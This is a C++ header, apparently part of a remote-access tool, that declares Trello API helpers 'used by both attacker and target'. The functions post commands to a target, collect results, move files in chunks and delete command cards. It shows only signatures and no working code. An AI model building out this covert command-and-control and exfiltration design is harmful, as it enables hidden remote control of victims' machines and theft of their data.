#pragma once
#include <string>
#include <vector>
#include <cstdint>

// Shared Trello API helpers used by both attacker and target.

std::string  UrlEncode(const std::string& value);
std::wstring BuildPath(const std::string& endpoint);

// Trello card titles are capped; keep upload/download command labels in sync.
std::string TruncateCardName(const std::string& name);
bool UploadResultNameMatches(const std::string& cardName, const std::string& uploadCmd);

std::string CreateTrelloList(const std::string& boardId, const std::string& listName);
std::string CreateTrelloCard(const std::string& listId, const std::string& cardName);
std::string PostResults(const std::string& command, const std::string& result, const std::string& listId);
std::string PostCommandToTarget(const std::string& cmdListId, const std::string& command);
void        DeleteCommandCard(const std::string& cardId);

bool UpdateCardDesc(const std::string& cardId, const std::string& description);
bool UploadCardAttachment(const std::string& cardId,
                          const std::string& fileName,
                          const std::vector<uint8_t>& data,
                          std::string& outAttachUrl);

// Chunked multi-part upload (files larger than one Trello attachment).
bool UploadFileToTrello(const std::string& filePath,
                        const std::string& cardId,
                        std::string& outAttachUrl,
                        std::string& outErrorMessage);

// Download + reassemble chunked attachments from a card onto the local disk.
bool DownloadCardFile(const std::string& cardId,
                      const std::string& localSavePath,
                      std::string& outErrorMessage);

bool FetchSingleResultForTarget(const std::string& resListId, std::string& command, std::string& output);
bool FetchAllResultsForTarget(const std::string& resListId);

void DeleteAllCardsInList(const std::string& listId);
bool ArchiveList(const std::string& listId);
void DeleteCardByNameInList(const std::string& listId, const std::string& cardName);
